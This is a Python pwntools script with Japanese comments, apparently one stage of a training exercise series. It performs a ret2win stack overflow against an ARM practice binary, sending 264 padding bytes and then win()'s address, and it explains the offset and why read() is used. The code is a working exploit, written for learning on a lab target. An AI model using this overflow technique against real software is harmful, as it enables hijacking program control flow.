"""番外: canary が無ければ戻り先を `win()` に置くだけで勝てる（Lv7）。

題材 `hello_armhf_win` は No PIE・canary 無し・NX 有り。`win()` のアドレスは
ELF のシンボルから取る（`-marm` なので Thumb ビットは付かない）。

**実測**: 264 バイト（`char buf[256]` + 保存 r7/lr）で戻り先、`win` は `0x10514`。
`scanf("%s")` ではなく `read(2)` の題材にしてあるのは、`0x00010514` が必ず 0x00 を
含むため、NUL で切れる scanf だと 4 バイト目が書けず「たまに動く」段階になるから。
"""
from pwn import ELF, context, flat, p32

from .common import *  # noqa: F401,F403

from . import marker as stage_marker

MARKER = stage_marker(7).encode()
OFF_PC = 264


def run() -> bool:
    elf = ELF(binary("hello_armhf_win"), checksec=False)
    win = elf.symbols["win"]
    log.info(f"win = {win:#x}（-marm なので Thumb ビット無し）")

    for attempt in range(1, 4):
        io = spawn("hello_armhf_win")
        io.send(flat_arch(b"A" * OFF_PC, p32(win)))
        io.shutdown("send")
        out = io.recvall(timeout=8)
        rc = io.poll()
        io.close()
        if MARKER in out:
            log.success(f"ret2win 成功（{attempt} 回目、戻り先を {win:#x} に）")
            print(MARKER.decode())
            return True
        log.info(f"{attempt} 回目は失敗（exit {rc}）")

    log.failure("win() に到達できなかった")
    return False
